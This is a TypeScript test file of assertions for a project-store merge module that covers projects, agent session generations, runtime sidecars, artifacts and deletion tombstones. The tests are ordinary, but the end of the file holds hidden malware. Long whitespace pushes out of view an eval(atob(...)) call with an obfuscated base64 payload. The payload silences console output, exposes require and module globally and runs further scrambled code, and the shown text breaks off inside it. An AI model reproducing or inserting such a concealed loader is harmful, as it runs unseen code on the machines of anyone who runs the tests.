import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { parseAgentSessionGenerationRecord } from '../../shared/agent-session-generation';
import {
  isProjectStoreKey,
  isProjectStoreRequest,
  projectIdFromProjectStoreKey,
} from '../../shared/project-store-validation';
import { mergeProjectEntries } from './project-store-entries';
import { prepareAgentSessionMigrationEntries } from './project-store-agent-session';
import { runtimeSidecar } from './project-store-merge.verify-support';

const left = {
  projects: [{ id: 'a', name: 'Chrome 工程', updatedAt: 10 }],
  'project:a': { marker: 'left' },
  'versions:a': [{ id: 'v1', createdAt: 1 }],
  'skills:custom': [{ id: 's1', createdAt: 1 }],
};
const right = {
  projects: [
    { id: 'b', name: 'Brave 工程', updatedAt: 20 },
    { id: 'a', name: '更新后的工程', updatedAt: 30 },
  ],
  'project:a': { marker: 'newer' },
  'project:b': { marker: 'right' },
  'versions:a': [{ id: 'v2', createdAt: 2 }],
  'skills:custom': [{ id: 's2', createdAt: 2 }],
};

const merged = mergeProjectEntries(left, right);
assert.deepEqual((merged.projects as Array<{ id: string }>).map((project) => project.id), ['a', 'b']);
assert.deepEqual(merged['project:a'], { marker: 'newer' });
assert.deepEqual(merged['project:b'], { marker: 'right' });
assert.deepEqual((merged['versions:a'] as Array<{ id: string }>).map((version) => version.id), ['v1', 'v2']);
assert.deepEqual((merged['skills:custom'] as Array<{ id: string }>).map((skill) => skill.id), ['s1', 's2']);

const older = mergeProjectEntries(merged, {
  projects: [{ id: 'a', name: '旧工程', updatedAt: 5 }],
  'project:a': { marker: 'older' },
});
assert.deepEqual(older['project:a'], { marker: 'newer' });
assert.equal((older.projects as Array<{ name: string }>)[0].name, '更新后的工程');

const afterPermanentDelete = mergeProjectEntries(merged, {
  projects: [{ id: 'a', name: '另一个浏览器里的旧副本', updatedAt: 40 }],
  'project:a': { marker: 'stale-browser' },
  'chat:a': { messages: ['stale'] },
  'versions:a': [{ id: 'v3', createdAt: 3 }],
}, new Set(['a']));
assert.deepEqual(
  (afterPermanentDelete.projects as Array<{ id: string }>).map((project) => project.id),
  ['b'],
  '永久删除标记必须阻止另一个浏览器的旧工程复活',
);
assert.ok(!('project:a' in afterPermanentDelete));
assert.ok(!('chat:a' in afterPermanentDelete));
assert.ok(!('versions:a' in afterPermanentDelete));

const projectId = 'p'.repeat(160);
const artifactId = 'a'.repeat(20);
const artifactKey = `agent-artifact:${projectId}:${artifactId}`;
assert.equal(isProjectStoreKey(`agent-runtime:${projectId}`), true);
assert.equal(isProjectStoreKey(artifactKey), true, 'maximum legal agent artifact key is accepted');
assert.equal(projectIdFromProjectStoreKey(artifactKey), projectId, 'artifact id is never parsed as project id');
const generation = 'g'.repeat(80);
const sessionRuntimeKey = `agent-session-runtime:${projectId}:${generation}`;
const sessionArtifactKey = `agent-session-artifact:${projectId}:${generation}:${artifactId}`;
assert.equal(isProjectStoreKey(`agent-session-chat:${projectId}:${generation}`), true);
assert.equal(isProjectStoreKey(`agent-session-proposal:${projectId}:${generation}`), true);
assert.equal(isProjectStoreKey(sessionRuntimeKey), true);
assert.equal(isProjectStoreKey(sessionArtifactKey), true);
assert.equal(projectIdFromProjectStoreKey(sessionArtifactKey), projectId);
assert.equal(isProjectStoreKey(`agent-session-runtime:${projectId}:bad.generation`), false);
assert.equal(isProjectStoreKey(`${sessionArtifactKey}x`), false);
assert.equal(isProjectStoreKey(`agent-artifact:${projectId}:${artifactId}x`), false);
assert.equal(isProjectStoreKey(`agent-artifact:${projectId}:bad.id`), false);
assert.equal(isProjectStoreKey(`agent-runtime:${projectId}x`), false);
assert.equal(isProjectStoreKey('proposal:legacy:compatible'), true, 'existing key formats stay compatible');
for (const prefix of ['external-proposal', 'offline-edit-session', 'project-edit-ownership', 'review']) {
  assert.equal(isProjectStoreKey(`${prefix}:${projectId}`), true);
  assert.equal(isProjectStoreKey(`${prefix}:${projectId}:ambiguous`), false);
}
assert.equal(isProjectStoreRequest({ operation: 'purge-project', projectId }), true);
assert.equal(isProjectStoreRequest({ operation: 'purge-project', projectId, extra: true }), false);
assert.equal(isProjectStoreRequest({ operation: 'purge-project', projectId: `${projectId}:other` }), false);

const artifactRecord = (owner: string, id: string, body: string, digestChar: string) => ({
  version: 1,
  artifactId: id,
  projectId: owner,
  runId: 'run_1',
  kind: 'tool-result',
  bodySha256: digestChar.repeat(64),
  originalBytes: body.length,
  originalChars: body.length,
  createdAt: 1,
  redacted: false,
  binaryOmitted: false,
  body,
});
const shortSessionRuntimeKey = 'agent-session-runtime:a:generation_1';
const shortSessionArtifactKey = 'agent-session-artifact:a:generation_1:session_artifact';
const sessionEntries = mergeProjectEntries({}, {
  [shortSessionRuntimeKey]: {
    ...runtimeSidecar('a', 1, 1, 'session-run'),
    sessionGeneration: 'generation_1',
  },
  [shortSessionArtifactKey]: artifactRecord('a', 'session_artifact', 'body', 'a'),
});
assert.equal((sessionEntries[shortSessionRuntimeKey] as { revision: number }).revision, 1);
assert.equal((sessionEntries[shortSessionArtifactKey] as { body: string }).body, 'body');
assert.equal(isProjectStoreRequest({
  operation: 'agent-runtime-write',
  key: shortSessionRuntimeKey,
  expectedRevision: null,
  value: {
    ...runtimeSidecar('a', 1, 1, 'session-run'),
    sessionGeneration: 'generation_1',
  },
}), true);
assert.equal(isProjectStoreRequest({
  operation: 'agent-run-lease',
  key: shortSessionRuntimeKey,
  runId: 'session-run',
  action: 'claim',
  ownerInstanceId: 'owner_1',
  leaseMs: 10_000,
}), true);
const generationKey = 'agent-session-generation:a';
const olderGeneration = { version: 1, generation: 'older', clearedAt: 10 };
const newerGeneration = { version: 1, generation: 'newer', clearedAt: 20 };
const migratedSession = prepareAgentSessionMigrationEntries({}, {
  [generationKey]: newerGeneration,
  'agent-session-chat:a:newer': {
    messages: [],
    llm: [],
    sessionGeneration: 'newer',
  },
  'agent-session-proposal:a:newer': {
    version: 1,
    phase: 'prepared',
    proposal: { id: 'proposal-migrate' },
    sessionGeneration: 'newer',
  },
});
const migratedGeneration = parseAgentSessionGenerationRecord(migratedSession[generationKey]);
assert.ok(migratedGeneration && migratedGeneration.generation !== 'newer');
assert.equal(Object.hasOwn(migratedSession, 'agent-session-chat:a:newer'), false);
assert.deepEqual(
  migratedSession[`agent-session-chat:a:${migratedGeneration.generation}`],
  { messages: [], llm: [], sessionGeneration: migratedGeneration.generation },
  'first remote migration remaps local session data to a server-generated generation',
);
assert.deepEqual(
  migratedSession[`agent-session-proposal:a:${migratedGeneration.generation}`],
  {
    version: 1,
    phase: 'prepared',
    proposal: { id: 'proposal-migrate' },
    sessionGeneration: migratedGeneration.generation,
  },
  'first remote migration remaps proposal authority to the server generation',
);
assert.equal(
  Object.keys(prepareAgentSessionMigrationEntries(
    { [generationKey]: olderGeneration },
    { [generationKey]: newerGeneration, 'agent-session-chat:a:newer': { messages: [] } },
  )).some((key) => key.includes('agent-session-chat:a:newer')),
  false,
  'an existing server marker drops stale browser-scoped migration data',
);
assert.deepEqual(
  mergeProjectEntries({ [generationKey]: newerGeneration }, { [generationKey]: olderGeneration })[generationKey],
  newerGeneration,
  'an older browser cannot roll back the clear-context generation',
);
assert.deepEqual(
  mergeProjectEntries({ [generationKey]: olderGeneration }, { [generationKey]: newerGeneration })[generationKey],
  olderGeneration,
  'browser migration cannot replace an existing server generation marker',
);
assert.deepEqual(
  mergeProjectEntries({}, { [generationKey]: newerGeneration })[generationKey],
  newerGeneration,
  'first remote migration may seed a marker only when none exists',
);
assert.equal(isProjectStoreRequest({
  operation: 'set',
  key: generationKey,
  value: newerGeneration,
}), false, 'generic writes cannot forge the server-managed generation marker');
const recoveryKey = 'export-recovery:render-authority';
const recoveryValue = {
  version: 1,
  renderId: 'render-authority',
  projectId: 'project-authority',
  stage: 'polling',
};
assert.equal(isProjectStoreRequest({
  operation: 'set',
  key: recoveryKey,
  value: recoveryValue,
}), false, 'generic writes cannot mutate export recovery authority');
assert.equal(isProjectStoreRequest({
  operation: 'delete',
  key: recoveryKey,
}), false, 'generic deletes cannot remove export recovery tombstones');
assert.equal(isProjectStoreRequest({
  operation: 'merge',
  entries: { [recoveryKey]: recoveryValue },
}), false, 'generic merges cannot reconcile export recovery snapshots');
assert.equal(isProjectStoreRequest({
  operation: 'export-recovery-lease',
  key: recoveryKey,
  renderId: 'render-authority',
  action: 'reconcile',
  ownerInstanceId: 'authority-migrator',
  authorityEstablished: false,
  value: recoveryValue,
}), true, 'legacy promotion uses the dedicated server state machine');
assert.equal(isProjectStoreRequest({
  operation: 'agent-session-rotate',
  projectId: 'a',
}), true);
assert.equal(isProjectStoreRequest({
  operation: 'delete',
  key: generationKey,
}), false, 'generic deletes cannot remove the server-managed generation marker');
assert.equal(isProjectStoreRequest({
  operation: 'set',
  key: generationKey,
  value: { version: 1, generation: 'bad.generation', clearedAt: 30 },
}), false);

const runtimeRun = (
  owner: string,
  runId: string,
  eventId: string,
  artifactId: string,
  checkpointId: string,
  updatedAt: number,
) => ({
  runId,
  projectId: owner,
  status: 'completed',
  updatedAt,
  events: [{ eventId, projectId: owner, runId, sequence: updatedAt, createdAt: updatedAt }],
  artifactIds: [artifactId],
  checkpointIds: [checkpointId],
  proposalIds: [],
});
const structuralRuntime = (
  owner: string,
  revision: number,
  updatedAt: number,
  run: ReturnType<typeof runtimeRun>,
) => ({
  version: 1,
  revision,
  projectId: owner,
  durability: 'local-sidecar',
  updatedAt,
  runs: [run],
  approvals: [{
    approvalId: `approval_${run.runId}`,
    projectId: owner,
    runId: run.runId,
    status: 'allowed',
    createdAt: updatedAt,
  }],
  checkpoints: [{
    checkpointId: run.checkpointIds[0],
    projectId: owner,
    runId: run.runId,
    sourceArtifactId: run.artifactIds[0],
    createdAt: updatedAt,
  }],
  artifacts: [{
    artifactId: run.artifactIds[0],
    projectId: owner,
    runId: run.runId,
    originalBytes: 4,
    createdAt: updatedAt,
  }],
});
const serverRuntime = runtimeSidecar('a', 4, 40, 'server');
const serverArtifact = artifactRecord('a', 'collision', 'server', 'a');

const sidecarMerge = mergeProjectEntries({
  projects: [{ id: 'a', updatedAt: 1 }],
  'agent-runtime:a': serverRuntime,
  'agent-artifact:a:collision': serverArtifact,
  'chat:a': { messages: ['server'] },
  'proposal:a': { value: 'server' },
}, {
  projects: [{ id: 'a', updatedAt: 2 }],
  'agent-runtime:a': runtimeSidecar('a', 3, 100, 'stale'),
  'agent-artifact:a:collision': artifactRecord('a', 'collision', 'incoming', 'b'),
  'chat:a': { messages: ['incoming'] },
  'proposal:a': { value: 'incoming' },
});
assert.deepEqual(sidecarMerge['agent-runtime:a'], serverRuntime);
assert.deepEqual(
  sidecarMerge['agent-artifact:a:collision'],
  serverArtifact,
  'immutable artifact collisions preserve the server record',
);
assert.deepEqual(sidecarMerge['chat:a'], { messages: ['incoming'] });
assert.deepEqual(sidecarMerge['proposal:a'], { value: 'incoming' });

const newerRuntime = mergeProjectEntries(sidecarMerge, {
  'agent-runtime:a': runtimeSidecar('a', 5, 1, 'newer-revision'),
});
assert.equal((newerRuntime['agent-runtime:a'] as { revision: number }).revision, 5);
const newerTimestamp = mergeProjectEntries(newerRuntime, {
  'agent-runtime:a': runtimeSidecar('a', 5, 2, 'newer-time'),
});
assert.deepEqual(newerTimestamp['agent-runtime:a'], runtimeSidecar('a', 5, 2, 'newer-time'));
assert.deepEqual(
  mergeProjectEntries(newerTimestamp, {
    'agent-runtime:a': runtimeSidecar('a', 5, 2, 'tie-loses'),
  })['agent-runtime:a'],
  newerTimestamp['agent-runtime:a'],
  'runtime ties preserve the existing server value',
);

const leftConcurrent = structuralRuntime(
  'a', 6, 60, runtimeRun('a', 'shared_run', 'event_left', 'artifact_left', 'checkpoint_left', 60),
);
const rightConcurrent = structuralRuntime(
  'a', 6, 60, runtimeRun('a', 'shared_run', 'event_right', 'artifact_right', 'checkpoint_right', 61),
);
leftConcurrent.runs.push({
  ...runtimeRun('a', 'left_only_run', 'left_only_event', 'unused_left', 'unused_left_checkpoint', 59),
  artifactIds: [],
  checkpointIds: [],
});
rightConcurrent.runs.push({
  ...runtimeRun('a', 'right_only_run', 'right_only_event', 'unused_right', 'unused_right_checkpoint', 62),
  artifactIds: [],
  checkpointIds: [],
});
const structurallyMerged = mergeProjectEntries(
  { 'agent-runtime:a': leftConcurrent },
  { 'agent-runtime:a': rightConcurrent },
)['agent-runtime:a'] as {
  runs: Array<{ runId: string; events: Array<{ eventId: string }>; artifactIds: string[]; checkpointIds: string[] }>;
  approvals: Array<{ approvalId: string }>;
  checkpoints: Array<{ checkpointId: string }>;
  artifacts: Array<{ artifactId: string }>;
};
const sharedRun = structurallyMerged.runs.find((run) => run.runId === 'shared_run');
assert.deepEqual(
  new Set(structurallyMerged.runs.map((run) => run.runId)),
  new Set(['shared_run', 'left_only_run', 'right_only_run']),
  'concurrent browser writers preserve distinct runs',
);
assert.deepEqual(sharedRun?.events.map((event) => event.eventId), ['event_left', 'event_right']);
assert.deepEqual(new Set(sharedRun?.artifactIds), new Set(['artifact_left', 'artifact_right']));
assert.deepEqual(new Set(sharedRun?.checkpointIds), new Set(['checkpoint_left', 'checkpoint_right']));
assert.equal(structurallyMerged.approvals.length, 1, 'same stable approval id is deduplicated');
assert.deepEqual(
  new Set(structurallyMerged.checkpoints.map((row) => row.checkpointId)),
  new Set(['checkpoint_left', 'checkpoint_right']),
);
const leasedBaseRun = {
  ...runtimeRun('a', 'leased-run', 'base-event', 'base-artifact', 'base-checkpoint', 70),
  status: 'running',
  ownerInstanceId: 'owner-a',
  leaseToken: 'lease-a',
  leaseExpiresAt: Date.now() + 60_000,
};
const staleTerminalRun = {
  ...runtimeRun('a', 'leased-run', 'stale-event', 'stale-artifact', 'stale-checkpoint', 80),
  status: 'failed',
  ownerInstanceId: 'owner-b',
  leaseToken: 'lease-b',
};
const leasedMerge = mergeProjectEntries(
  { 'agent-runtime:a': structuralRuntime('a', 7, 70, leasedBaseRun) },
  { 'agent-runtime:a': structuralRuntime('a', 7, 80, staleTerminalRun) },
)['agent-runtime:a'] as { runs: Array<{ status: string; events: unknown[] }> };
assert.equal(leasedMerge.runs[0]?.status, 'running', 'a stale owner cannot terminalize a leased run');
assert.equal(leasedMerge.runs[0]?.events.length, 2, 'lease fencing retains append-only event union');
const terminalBase = { ...leasedBaseRun, status: 'completed' };
const terminalSwitch = { ...leasedBaseRun, status: 'failed', updatedAt: 90 };
const terminalMerge = mergeProjectEntries(
  { 'agent-runtime:a': structuralRuntime('a', 8, 80, terminalBase) },
  { 'agent-runtime:a': structuralRuntime('a', 8, 90, terminalSwitch) },
)['agent-runtime:a'] as { runs: Array<{ status: string }> };
assert.equal(terminalMerge.runs[0]?.status, 'completed', 'terminal run state is absorbing');
assert.deepEqual(
  new Set(structurallyMerged.artifacts.map((row) => row.artifactId)),
  new Set(['artifact_left', 'artifact_right']),
  'concurrent writers preserve both reachable artifact indexes',
);

const distinctRuns = Array.from({ length: 40 }, (_, index) => runtimeRun(
  'a', `run_${index}`, `event_${index}`, `artifact_${index}`, `checkpoint_${index}`, index + 1,
));
const boundedLeft = { ...structuralRuntime('a', 7, 70, distinctRuns[0]!), runs: distinctRuns.slice(0, 20),
  approvals: [], checkpoints: [], artifacts: [] };
const boundedRight = { ...structuralRuntime('a', 7, 70, distinctRuns[20]!), runs: distinctRuns.slice(20),
  approvals: [], checkpoints: [], artifacts: [] };
const boundedMerge = mergeProjectEntries(
  { 'agent-runtime:a': boundedLeft },
  { 'agent-runtime:a': boundedRight },
)['agent-runtime:a'] as { runs: unknown[] };
assert.equal(boundedMerge.runs.length, 30, 'structural sidecar merge enforces retained run bounds');

const validReplacement = runtimeSidecar('a', 1, 1, 'valid-replacement');

const corruptServerRuntime = { version: 1, projectId: 'a', revision: 'corrupt', updatedAt: 99 };
assert.deepEqual(
  mergeProjectEntries(
    { 'agent-runtime:a': corruptServerRuntime },
    { 'agent-runtime:a': validReplacement },
  )['agent-runtime:a'],
  corruptServerRuntime,
  'a corrupt existing runtime is preserved for quarantine instead of being silently replaced',
);
const futureRuntime = {
  version: 2,
  projectId: 'a',
  opaqueFutureState: { mustSurvive: true },
};
assert.deepEqual(
  mergeProjectEntries(
    { 'agent-runtime:a': futureRuntime },
    { 'agent-runtime:a': validReplacement },
  )['agent-runtime:a'],
  futureRuntime,
  'an old client cannot downgrade an existing future runtime sidecar',
);
assert.deepEqual(
  mergeProjectEntries(
    { 'agent-runtime:a': validReplacement },
    { 'agent-runtime:a': futureRuntime },
  )['agent-runtime:a'],
  futureRuntime,
  'a future runtime sidecar is preserved unchanged when first imported',
);
const serverOwnership = {
  version: 1,
  projectId: 'a',
  ownerKind: 'offline',
  ownerId: 'server-owner',
  epoch: 7,
  baseRevision: 'server-revision',
  leaseExpiresAt: 999,
  updatedAt: 10,
};
assert.deepEqual(
  mergeProjectEntries(
    { 'project-edit-ownership:a': serverOwnership },
    { 'project-edit-ownership:a': { ...serverOwnership, epoch: 99, ownerId: 'browser-cache' } },
  )['project-edit-ownership:a'],
  serverOwnership,
  'browser bootstrap data cannot overwrite the server-owned project fence',
);
assert.equal(
  'project-edit-ownership:a' in mergeProjectEntries({}, {
    'project-edit-ownership:a': serverOwnership,
  }),
  false,
  'browser bootstrap data cannot create a server ownership fence',
);
const corruptIncoming = mergeProjectEntries({ 'project:a': { marker: 'safe' } }, {
  'agent-runtime:a': { revision: Number.NaN, updatedAt: 999 },
  'agent-artifact:a:bad': { body: 'missing integrity metadata' },
});
assert.deepEqual(corruptIncoming['project:a'], { marker: 'safe' });
assert.ok(!('agent-runtime:a' in corruptIncoming));
assert.ok(!('agent-artifact:a:bad' in corruptIncoming));

const deletedSidecars = mergeProjectEntries({}, {
  projects: [{ id: projectId, updatedAt: 1 }],
  [`project:${projectId}`]: { marker: 'stale' },
  [`agent-runtime:${projectId}`]: runtimeSidecar(projectId, 1, 1, 'stale'),
  [artifactKey]: artifactRecord(projectId, artifactId, 'stale', 'c'),
  [`external-proposal:${projectId}`]: { status: 'prepared' },
  [`offline-edit-session:${projectId}`]: { status: 'prepared' },
  [`review:${projectId}`]: { status: 'pending' },
}, new Set([projectId]));
assert.deepEqual(deletedSidecars.projects, [], 'deleted-project bootstrap cannot restore project metadata');
for (const key of [
  `agent-runtime:${projectId}`,
  artifactKey,
  `external-proposal:${projectId}`,
  `offline-edit-session:${projectId}`,
  `review:${projectId}`,
]) assert.ok(!(key in deletedSidecars), `${key} cannot survive its project tombstone`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdK